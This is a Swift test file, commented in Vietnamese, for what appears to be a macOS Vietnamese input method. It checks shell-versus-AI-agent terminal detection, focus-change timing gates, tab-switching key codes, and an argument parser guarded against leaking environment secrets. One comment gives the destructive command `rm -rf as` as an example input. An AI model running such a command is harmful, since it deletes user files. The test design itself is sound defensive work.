expect(snap(100, mixed, nil, nil), "shell", "chưa có lần dò trước")
expect(snap(100, mixed, part(titleShell), prevAgent), "shell", "đọc được tiêu đề thì tính lại")
expect(snap(100, mixed, part(titleClaude), prevAgent, moved: true), "agent", "focus đổi, đọc được tiêu đề claude")
// Không tty nào chạy agent: shell trong mọi trường hợp, dù lần trước ghi agent
let fakeAgent = TerminalFocus.Snapshot(terminalPID: 100, kinds: [1: false, 2: false],
                                       shellFingerprints: TerminalFocus.decide(terminalPID: 100, ttys: [1: zshTTY, 2: zshTTY],
                                           titleProcess: nil, previous: nil, focusMayHaveMoved: false).shellFingerprints,
                                       kind: .agent)
for (title, moved) in [(nil, false), (nil, true), (part(titleClaude), false), (part(titleClaude), true)] as [(String?, Bool)] {
    expect(snap(100, [1: zshTTY, 2: zshTTY], title, fakeAgent, moved: moved), "shell",
           "không tty agent, tiêu đề \(title ?? "nil"), đổi focus \(moved)")
}
let prevShell = TerminalFocus.decide(terminalPID: 100, ttys: mixed, titleProcess: part(titleShell), previous: nil,
                                     focusMayHaveMoved: false)
expect(snap(100, mixed, nil, prevShell), "shell", "không đọc được tiêu đề, giữ shell")
expect(TerminalFocus.decide(terminalPID: 100, ttys: [1: claudeTTY], titleProcess: nil, previous: nil,
                            focusMayHaveMoved: true).isMixed ? "lẫn" : "không", "không", "mọi tty agent: không lẫn lộn")
// Chốt tin tiêu đề sau sự kiện đổi focus (TM-14): tab A chạy claude, tab B là zsh, click sang B lúc 10,0 s. Terminal
// chưa kịp đổi tab nên lần dò ở +0,05 s đọc ra tiêu đề tab A. Gõ `rm -rf as` trong 1 s không được ra `rm -rf á`.
var gate = FocusGate()
expect(gate.mayHaveMoved ? "cờ" : "không", "không", "chốt mới: không có cờ")
expect(gate.trustsTitle(probeStart: 0) ? "tin" : "không", "tin", "chốt mới: tin tiêu đề")
gate.focusMoved(at: 10)
expect(gate.trustsTitle(probeStart: 10.05) ? "tin" : "không", "không", "+0,05 s: không tin tiêu đề")
expect(gate.trustsTitle(probeStart: 10.299) ? "tin" : "không", "không", "+0,299 s: không tin tiêu đề")
expect(gate.trustsTitle(probeStart: 10.3) ? "tin" : "không", "tin", "đúng mốc settle: tin")
gate.focusMoved(at: 9)  // sự kiện tới trễ mang thời điểm cũ: không lùi mốc
expect(gate.lastMove == 10 ? "ok" : "sai", "ok", "mốc chỉ tiến")
gate.probeFinished(startedAt: 10.05, titleRead: true)
expect(gate.mayHaveMoved ? "cờ" : "không", "cờ", "dò trước mốc settle, đọc được tiêu đề: không xoá cờ")
gate.probeFinished(startedAt: 10.35, titleRead: false)
expect(gate.mayHaveMoved ? "cờ" : "không", "cờ", "dò sau mốc, không đọc được tiêu đề: không xoá cờ")
gate.probeFinished(startedAt: 10.35, titleRead: true)
expect(gate.mayHaveMoved ? "cờ" : "không", "không", "dò sau mốc, đọc được tiêu đề: xoá cờ")
gate.focusMoved(at: 11)
expect(gate.trustsTitle(probeStart: 10.9) ? "tin" : "không", "không", "lần dò bắt đầu trước sự kiện mới: không tin")
gate.probeFinished(startedAt: 10.9, titleRead: true)
expect(gate.mayHaveMoved ? "cờ" : "không", "cờ", "lần dò bắt đầu trước sự kiện mới không xoá cờ")

/// Dò lúc `at` sau một click lúc 10,0 s; trả loại và còn cờ không.
func gated(_ ttys: [Int32: TerminalFocus.TTY], _ title: String?, at: TimeInterval, prev: TerminalFocus.Snapshot? = nil,
           gate start: FocusGate? = nil) -> (kind: String, flag: Bool, gate: FocusGate) {
    var g = start ?? { var g = FocusGate(); g.focusMoved(at: 10); return g }()
    let s = TerminalFocus.decide(terminalPID: 100, ttys: ttys, title: title, previous: prev, gate: &g, probeStart: at)
    return (s.kind == .agent ? "agent" : "shell", g.mayHaveMoved, g)
}
let early = gated(mixed, titleClaude, at: 10.05, prev: prevAgent)
expect(early.kind, "shell", "+0,05 s, lẫn lộn, tiêu đề tab cũ claude: shell")
expect(early.flag ? "cờ" : "không", "cờ", "+0,05 s: cờ còn")
expect(gated(mixed, nil, at: 10.05, prev: prevAgent).kind, "shell", "+0,05 s, lẫn lộn, không đọc được tiêu đề: không giữ agent")
let settledShell = gated(mixed, titleShell, at: 10.35, gate: early.gate)
expect(settledShell.kind, "shell", "+0,35 s, tiêu đề -zsh: shell")
expect(settledShell.flag ? "cờ" : "không", "không", "+0,35 s, đọc được tiêu đề: xoá cờ")
let settledAgent = gated(mixed, titleClaude, at: 10.35, gate: early.gate)
expect(settledAgent.kind, "agent", "+0,35 s, tiêu đề claude: agent")
expect(settledAgent.flag ? "cờ" : "không", "không", "+0,35 s, tiêu đề claude: xoá cờ")
expect(gated(mixed, nil, at: 10.35, prev: prevAgent).kind, "shell", "+0,35 s, không đọc được tiêu đề: cờ còn, shell")
expect(gated(mixed, nil, at: 10.35, prev: prevAgent).flag ? "cờ" : "không", "cờ", "+0,35 s, không đọc được tiêu đề: cờ còn")
// Sau khi cờ đã xoá, Terminal bận không trả tiêu đề: giữ kết quả trước như cũ
let afterSettle = TerminalFocus.decide(terminalPID: 100, ttys: mixed, title: titleClaude, previous: nil,
                                       gate: &gate, probeStart: 11.4)
expect(afterSettle.kind == .agent && !gate.mayHaveMoved ? "ok" : "sai", "ok", "dò sau mốc sự kiện mới: agent, xoá cờ")
expect(TerminalFocus.decide(terminalPID: 100, ttys: mixed, title: nil, previous: afterSettle, gate: &gate,
                            probeStart: 12).kind == .agent ? "agent" : "shell", "agent", "hết cờ, tiêu đề quá giờ: giữ agent")
// Đọc được tiêu đề không tách được phần tiến trình: tính lại, không giữ agent
expect(TerminalFocus.decide(terminalPID: 100, ttys: mixed, title: "macos", previous: afterSettle, gate: &gate,
                            probeStart: 13).kind == .agent ? "agent" : "shell", "shell", "tiêu đề không có phần tiến trình")
// Mọi tty agent: agent bất kể thời điểm; không tty agent: shell bất kể thời điểm và tiêu đề
let allAgent: [Int32: TerminalFocus.TTY] = [1: claudeTTY, 2: opencodeTTY]
for at in [10.0, 10.05, 10.29, 10.35, 12.0] {
    for title in [nil, titleClaude, titleShell] as [String?] {
        expect(gated(allAgent, title, at: at).kind, "agent", "mọi tty agent, +\(at - 10) s, tiêu đề \(title ?? "nil")")
        expect(gated([1: zshTTY, 2: tty(false, "vim")], title, at: at, prev: fakeAgent).kind, "shell",
               "không tty agent, +\(at - 10) s, tiêu đề \(title ?? "nil")")
    }
}
// Phím đặt cờ đổi focus: chỉ phím đổi tab, cửa sổ, Space (mã phím ANSI)
func moves(_ code: UInt16, cmd: Bool = false, ctrl: Bool = false) -> String {
    FocusKeys.mayMoveFocus(keyCode: code, command: cmd, control: ctrl) ? "đổi" : "không"
}
for (code, name) in [(33, "["), (30, "]"), (18, "1"), (25, "9"), (13, "W"), (45, "N"), (17, "T"), (50, "`")] as [(UInt16, String)] {
    expect(moves(code, cmd: true), "đổi", "⌘\(name)")
    expect(moves(code), "không", "\(name) không có ⌘")
}
for (code, name) in [(48, "Tab"), (123, "←"), (124, "→"), (125, "↓"), (126, "↑"), (18, "1"), (23, "5")] as [(UInt16, String)] {
    expect(moves(code, ctrl: true), "đổi", "⌃\(name)")
}
expect(moves(99), "đổi", "F3")
expect(moves(160), "đổi", "Mission Control")
for (code, name) in [(9, "V"), (8, "C"), (0, "A"), (6, "Z"), (15, "R"), (29, "0"), (49, "Space"), (36, "Return")] as [(UInt16, String)] {
    expect(moves(code, cmd: true), "không", "⌘\(name)")
    expect(moves(code, ctrl: true), "không", "⌃\(name)")
}
expect(moves(48, cmd: true), "không", "⌘Tab (đổi app: frontmostChanged lo)")
expect(moves(123, cmd: true), "không", "⌘← (về đầu dòng)")
expect(moves(13, ctrl: true), "không", "⌃W (xoá từ trong shell)")
expect(moves(17, ctrl: true), "không", "⌃T")
expect(moves(0), "không", "a")
// ⌘M (thu nhỏ cửa sổ), ⇧⌘\ (xem mọi tab) đổi cửa sổ hay tab
expect(moves(46, cmd: true), "đổi", "⌘M")
expect(moves(42, cmd: true), "đổi", "⇧⌘\\")
expect(moves(46), "không", "m không có ⌘")
expect(moves(42), "không", "\\ không có ⌘")
expect(moves(46, ctrl: true), "không", "⌃M (Return trong shell)")
// Còn nút chuột đang nhấn (kéo tab, nhấn giữ menu Window rồi nhả sau hơn 0,35 s): Terminal chỉ đổi tab lúc nhả, nên
// lần dò giữa chừng đọc tiêu đề tab cũ. Không tin tiêu đề đó, không xoá cờ, ca lẫn lộn ra shell (TM-14).
var heldGate = FocusGate()
heldGate.focusMoved(at: 10)
expect(heldGate.trustsTitle(probeStart: 10.35, mouseDown: true) ? "tin" : "không", "không", "chuột còn nhấn: không tin tiêu đề")
expect(heldGate.trustsTitle(probeStart: 10.35) ? "tin" : "không", "tin", "chuột đã nhả, qua mốc settle: tin tiêu đề")
expect(FocusGate().trustsTitle(probeStart: 0, mouseDown: true) ? "tin" : "không", "không", "chốt mới, chuột còn nhấn: không tin")
let heldProbe = TerminalFocus.decide(terminalPID: 100, ttys: mixed, title: titleClaude, previous: prevAgent,
                                     gate: &heldGate, probeStart: 10.35, mouseDown: true)
expect(heldProbe.kind == .agent ? "agent" : "shell", "shell", "+0,35 s, chuột còn nhấn, tiêu đề tab cũ claude: shell")
expect(heldGate.mayHaveMoved ? "cờ" : "không", "cờ", "+0,35 s, chuột còn nhấn: không xoá cờ")
let heldLater = TerminalFocus.decide(terminalPID: 100, ttys: mixed, title: titleClaude, previous: prevAgent,
                                     gate: &heldGate, probeStart: 11.5, mouseDown: true)
expect(heldLater.kind == .agent ? "agent" : "shell", "shell", "+1,5 s, chuột vẫn nhấn: shell")
expect(heldGate.mayHaveMoved ? "cờ" : "không", "cờ", "+1,5 s, chuột vẫn nhấn: cờ còn")
var heldNoFlag = FocusGate()
let heldTimeout = TerminalFocus.decide(terminalPID: 100, ttys: mixed, title: nil, previous: afterSettle,
                                       gate: &heldNoFlag, probeStart: 20, mouseDown: true)
expect(heldTimeout.kind == .agent ? "agent" : "shell", "shell", "chuột còn nhấn, tiêu đề quá giờ: không giữ agent")
var heldAllAgent = FocusGate()
heldAllAgent.focusMoved(at: 10)
expect(TerminalFocus.decide(terminalPID: 100, ttys: allAgent, title: nil, previous: nil, gate: &heldAllAgent,
                            probeStart: 10.35, mouseDown: true).kind == .agent ? "agent" : "shell", "agent",
       "chuột còn nhấn, mọi tty agent: agent")
// Nhả chuột lúc 10,5 s (tab B -zsh vừa hiện), dò ở +0,35 s sau đó đọc được "-zsh": shell, xoá cờ
var releasedGate = heldGate
releasedGate.focusMoved(at: 10.5)
expect(releasedGate.trustsTitle(probeStart: 10.6) ? "tin" : "không", "không", "+0,1 s sau khi nhả: chưa tin")
let released = TerminalFocus.decide(terminalPID: 100, ttys: mixed, title: titleShell, previous: prevAgent,
                                    gate: &releasedGate, probeStart: 10.85)
expect(released.kind == .agent ? "agent" : "shell", "shell", "nhả chuột, +0,35 s, tiêu đề -zsh: shell")
expect(releasedGate.mayHaveMoved ? "cờ" : "không", "không", "nhả chuột, +0,35 s, tiêu đề -zsh: xoá cờ")
var releasedToAgent = heldGate
releasedToAgent.focusMoved(at: 10.5)
let releasedAgent = TerminalFocus.decide(terminalPID: 100, ttys: mixed, title: titleClaude, previous: nil,
                                         gate: &releasedToAgent, probeStart: 10.85)
expect(releasedAgent.kind == .agent && !releasedToAgent.mayHaveMoved ? "ok" : "sai", "ok",
       "nhả chuột, +0,35 s, tiêu đề claude: agent, xoá cờ")
// Dò lại sau lần dò settle mà cờ vẫn còn: cách 0,25 s, tối đa 4 lần; sự kiện mới đặt lại
var retry = SettleRetry()
var retryDelays: [String] = []
for _ in 0..<6 { retryDelays.append(retry.next(flagStillSet: true).map { "\($0)" } ?? "nil") }
expect(retryDelays.joined(separator: ","), "0.25,0.25,0.25,0.25,nil,nil", "cờ còn mãi: dò lại đúng 4 lần")
retry.reset()
expect(retry.next(flagStillSet: true).map { "\($0)" } ?? "nil", "0.25", "sự kiện mới: đếm lại từ đầu")
expect("\(retry.count)", "1", "đếm một lần sau khi đặt lại")
expect(retry.next(flagStillSet: false).map { "\($0)" } ?? "nil", "nil", "cờ đã xoá: không dò lại")
expect("\(retry.count)", "1", "cờ đã xoá: không tốn lượt")
// Bộ đệm KERN_PROCARGS2 (TM-13): không bao giờ trả biến môi trường, không đọc tràn.
// Dựng theo bố cục thật (đo bằng chương trình C execve argv[0] rỗng, đường dẫn 119–135 byte): sau NUL của đường dẫn,
// NUL đệm tới khi độ dài vùng chuỗi (tính từ ngay sau argc) chia hết cho 8. `pad` chỉ đặt khi thử bộ đệm lệch chuẩn.
func procBuffer(argc: Int32, exec: String, pad: Int? = nil, args: [String], env: [String] = []) -> [UInt8] {
    var b = withUnsafeBytes(of: argc) { Array($0) }
    let used = exec.utf8.count + 1
    b += Array(exec.utf8) + [0] + Array(repeating: UInt8(0), count: pad ?? (8 - used % 8) % 8)
    for a in args + env { b += Array(a.utf8) + [0] }
    return b
}
func parsed(_ b: [UInt8], maxArgs: Int = 3) -> String {
    let r = ProcArgs.parse(b, maxArgs: maxArgs)
    return ([r.execPath ?? "nil"] + r.argv).joined(separator: "|")
}
let withEnv = procBuffer(argc: 2, exec: "/opt/homebrew/bin/node", args: ["node", "/opt/homebrew/bin/codex"],
                         env: ["TOKEN=secret", "HOME=/Users/x"])
expect(parsed(withEnv), "/opt/homebrew/bin/node|node|/opt/homebrew/bin/codex", "procargs có biến môi trường")
expect(parsed(withEnv).contains("TOKEN") || parsed(withEnv).contains("HOME") ? "lộ" : "kín", "kín", "không trả biến môi trường")
let manyArgs = procBuffer(argc: 5, exec: "/bin/x", args: ["a", "b", "c", "d", "e"], env: ["TOKEN=secret"])
expect(parsed(manyArgs), "/bin/x|a|b|c", "tối đa 3 argv")
expect(ProcArgs.parse(manyArgs).argv.joined(separator: "|"), "a|b", "mặc định chỉ argv[0] và argv[1]")
expect(parsed(manyArgs, maxArgs: 10).contains("TOKEN") ? "lộ" : "kín", "kín", "maxArgs lớn vẫn dừng ở argc")
expect(parsed(procBuffer(argc: Int32.max, exec: "/bin/x", args: ["a", "b"])), "/bin/x|a|b", "argc lớn hơn số chuỗi")
expect(parsed(procBuffer(argc: -1, exec: "/bin/x", args: ["a"])), "/bin/x", "argc âm")
expect(parsed(procBuffer(argc: 1, exec: "/bin/x", pad: 0, args: ["a"])), "/bin/x|a", "không có NUL đệm")
expect(parsed([]), "nil", "bộ đệm 0 byte")
expect(parsed([1, 0]), "nil", "bộ đệm 2 byte")
expect(parsed(withUnsafeBytes(of: Int32(3)) { Array($0) }), "nil", "bộ đệm 4 byte")
expect(parsed(withUnsafeBytes(of: Int32(1)) { Array($0) } + Array("/bin/x".utf8)), "nil", "đường dẫn không có NUL")
let cut = procBuffer(argc: 3, exec: "/bin/x", args: ["a", "bbbb"])
expect(parsed(Array(cut.dropLast(3))), "/bin/x|a", "bộ đệm cụt giữa argv")
// argv[0] rỗng: chỉ là một NUL ngay sau phần đệm. Bỏ nhầm nó thì đọc lố sang biến môi trường.
var emptyArgv0Leaks = 0, emptyArgv0Wrong = 0
for n in 1...17 {
    let exec = "/" + String(repeating: "p", count: n)  // đủ 8 khả năng đệm, cả ca không đệm (n = 7, 15)
    let b = procBuffer(argc: 2, exec: exec, args: ["", "m1"], env: ["TOKEN=secret", "HOME=/x"])
    for maxArgs in [1, 2, 3, 10] {
        let r = ProcArgs.parse(b, maxArgs: maxArgs)
        if r.argv.contains(where: { $0.contains("TOKEN") || $0.contains("HOME") }) { emptyArgv0Leaks += 1 }
        if r.argv != Array(["", "m1"].prefix(maxArgs)) || r.execPath != exec { emptyArgv0Wrong += 1 }
    }
}
expect("\(emptyArgv0Leaks)", "0", "argv[0] rỗng không lộ biến môi trường")
expect("\(emptyArgv0Wrong)", "0", "argv[0] rỗng tách đúng")
let emptyNoPad = procBuffer(argc: 1, exec: "/bin/ab", args: [""], env: ["TOKEN=secret"])  // 7 + NUL = 8: không đệm
expect(ProcArgs.parse(emptyNoPad).argv.map { "[\($0)]" }.joined(), "[]", "argv[0] rỗng, không đệm, argc 1")
let emptyThenEnvOnly = procBuffer(argc: 2, exec: "/bin/ab", args: ["", ""], env: ["TOKEN=secret"])
expect(ProcArgs.parse(emptyThenEnvOnly, maxArgs: 5).argv.contains { $0.contains("TOKEN") } ? "lộ" : "kín", "kín", "hai argv rỗng")
// Bộ đệm lệch chuẩn (nhiều NUL hơn phần đệm): đọc ra chuỗi rỗng, không bao giờ quá argc chuỗi nên không tới env
let extraPad = procBuffer(argc: 2, exec: "/bin/ab", pad: 9, args: ["node", "x"], env: ["TOKEN=secret"])
expect(ProcArgs.parse(extraPad, maxArgs: 10).argv.contains { $0.contains("TOKEN") } ? "lộ" : "kín", "kín", "đệm thừa")
let longArg = ProcArgs.parse(procBuffer(argc: 1, exec: "/bin/x", args: [String(repeating: "a", count: 2000)])).argv
expect("\(longArg.first?.utf8.count ?? 0)", "1024", "cắt chuỗi dài")

print("\(total - failures)/\(total) test đạt")
if failures > 0 { exit(1) }

